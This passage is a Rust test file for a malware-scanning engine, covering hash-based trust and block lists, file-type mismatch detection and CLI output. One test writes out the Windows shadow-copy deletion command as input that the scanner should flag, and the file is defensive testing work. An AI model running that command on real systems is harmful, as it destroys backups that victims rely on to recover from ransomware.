    let pe = minimal_pe(false, false);
    let report = scan_engine("holiday-photo.png", &pe, &[]);
    assert_eq!(report.type_info.kind, FileKind::Pe);
    let mismatch = finding(&report, "TYPE_MISMATCH_EXEC");
    assert_eq!(mismatch.evidence.layer, "Filename");
    assert!(mismatch.detail.contains("image"), "{}", mismatch.detail);
    assert!(mismatch.detail.contains("PE executable"), "{}", mismatch.detail);
    assert!(!has(&report, "EMBEDDED_EXECUTABLE"), "{:?}", ids(&report));
    assert_eq!(report.score, 58);
    assert_eq!(report.verdict, Verdict::Suspicious);

    // Correct executable extension has no mismatch.
    let report = scan_engine("tool.exe", &pe, &[]);
    assert!(report.findings.is_empty(), "{:?}", ids(&report));
    assert_eq!(report.verdict, Verdict::Clean);
}

fn entry(sha: &str, disposition: HashDisposition, label: &str, source: &str) -> HashEntry {
    HashEntry {
        sha256: sha.to_string(),
        disposition,
        label: label.to_string(),
        source: source.to_string(),
    }
}

#[test]
fn hash_intel_malicious_trusted_and_conflict_precedence() {
    let bytes = CRADLE.as_bytes();
    let sha = sha256_hex(bytes);

    // Malicious entry: adds HASH_LOCAL_MALICIOUS with full weight.
    let intel = vec![entry(&sha, HashDisposition::Malicious, "Synthetic test dropper", "Unit test")];
    let report = scan_engine("dropper.ps1", bytes, &intel);
    assert!(has(&report, "HASH_LOCAL_MALICIOUS"));
    assert!(has(&report, "PS_DOWNLOAD_EXEC"));
    assert_eq!(report.score, 100);
    assert_eq!(report.verdict, Verdict::Malicious);
    let m = report.hash_match.as_ref().expect("hash match");
    assert_eq!(m.disposition, HashDisposition::Malicious);
    assert_eq!(m.label, "Synthetic test dropper");
    assert!(!report.trusted_override);

    // Trusted entry only: overrides heuristic scoring but keeps findings.
    let intel = vec![entry(&sha, HashDisposition::Trusted, "Approved automation", "Unit test")];
    let report = scan_engine("dropper.ps1", bytes, &intel);
    assert!(has(&report, "HASH_LOCAL_TRUSTED"));
    assert!(has(&report, "PS_DOWNLOAD_EXEC"));
    assert_eq!(report.score, 0);
    assert_eq!(report.verdict, Verdict::Clean);
    assert!(report.trusted_override);
    assert!(report.summary.starts_with("Trusted:"));
    assert_eq!(report.hash_match.as_ref().unwrap().disposition, HashDisposition::Trusted);

    // Conflict: malicious match always wins over trust.
    let intel = vec![
        entry(&sha, HashDisposition::Trusted, "Approved automation", "Unit test"),
        entry(&sha, HashDisposition::Malicious, "Synthetic test dropper", "Unit test"),
    ];
    let report = scan_engine("dropper.ps1", bytes, &intel);
    assert!(has(&report, "HASH_LOCAL_MALICIOUS"));
    assert!(has(&report, "HASH_LOCAL_TRUSTED"));
    assert_eq!(report.score, 100);
    assert_eq!(report.verdict, Verdict::Malicious);
    assert!(!report.trusted_override);
    assert!(
        report.coverage.caveats.iter().any(|c| c.contains("trust") && c.contains("malicious")),
        "{:?}",
        report.coverage.caveats
    );

    // Unrelated entry has no effect.
    let other = vec![entry(&"0".repeat(64), HashDisposition::Malicious, "Other", "Unit test")];
    let report = scan_engine("dropper.ps1", bytes, &other);
    assert!(!has(&report, "HASH_LOCAL_MALICIOUS"));
    assert_eq!(report.score, 34);
    assert!(report.hash_match.is_none());
}

#[test]
fn cli_hash_file_drives_trusted_override_and_malicious_blocking() {
    let dir = TempDir::new("cli hash intel");
    let bytes = b"vssadmin.exe delete shadows /all /quiet\r\n";
    let file = dir.write("admin-script.txt", bytes);
    let sha = sha256_hex(bytes);

    let trusted_list = dir.write(
        "trusted.txt",
        format!("# test list\n{sha}\ttrusted\tApproved admin command\n").as_bytes(),
    );
    let out = cli(
        &dir,
        &[
            "--scan",
            file.to_str().unwrap(),
            "--hash-file",
            trusted_list.to_str().unwrap(),
            "--json",
        ],
    );
    let parsed = parse_cli_json(&out);
    assert!(has(&parsed.report, "SHADOW_COPY_DELETE"));
    assert!(has(&parsed.report, "HASH_LOCAL_TRUSTED"));
    assert_eq!(parsed.report.verdict, Verdict::Clean);
    assert_eq!(parsed.report.score, 0);
    assert!(parsed.report.trusted_override);
    assert_eq!(parsed.report.hash_match.as_ref().unwrap().label, "Approved admin command");
    assert_eq!(parsed.report.hash_match.as_ref().unwrap().source, "Local trust list");

    let bad_list = dir.write(
        "blocked.txt",
        format!("{sha}\tmalicious\tShadow-copy wiper\n").as_bytes(),
    );
    let out = cli(
        &dir,
        &[
            "--scan",
            file.to_str().unwrap(),
            "--hash-file",
            bad_list.to_str().unwrap(),
            "--json",
        ],
    );
    let parsed = parse_cli_json(&out);
    assert!(has(&parsed.report, "HASH_LOCAL_MALICIOUS"));
    assert_eq!(parsed.report.verdict, Verdict::Malicious);
    assert_eq!(parsed.report.score, 100);
    assert!(!parsed.report.trusted_override);
    assert_eq!(parsed.report.hash_match.as_ref().unwrap().label, "Shadow-copy wiper");
    assert_eq!(parsed.report.hash_match.as_ref().unwrap().source, "Local list");
}

#[test]
fn hash_list_loader_and_example_are_consistent() {
    let dir = TempDir::new("hash loader");
    let list = dir.write(
        "hashes.txt",
        format!(
            "\u{feff}# local list\n\n{sha}\tmalicious\tBad thing\n{sha2}\ttrusted\tGood thing\nbadline\n",
            sha = "a".repeat(64),
            sha2 = "B".repeat(64)
        )
        .as_bytes(),
    );
    let intel = HashIntel::load_from_path(&list);
    assert_eq!(intel.entries.len(), 2);
    assert_eq!(intel.status.malicious, 1);
    assert_eq!(intel.status.trusted, 1);
    assert_eq!(intel.status.state, "Loaded");
    assert_eq!(intel.status.warnings.len(), 1);
    assert!(intel.entries[1].sha256.chars().all(|c| c.is_ascii_lowercase()));
    assert!(powrx::hash_intel::EXAMPLE_HASHES_TXT.contains("malicious|trusted"));
}
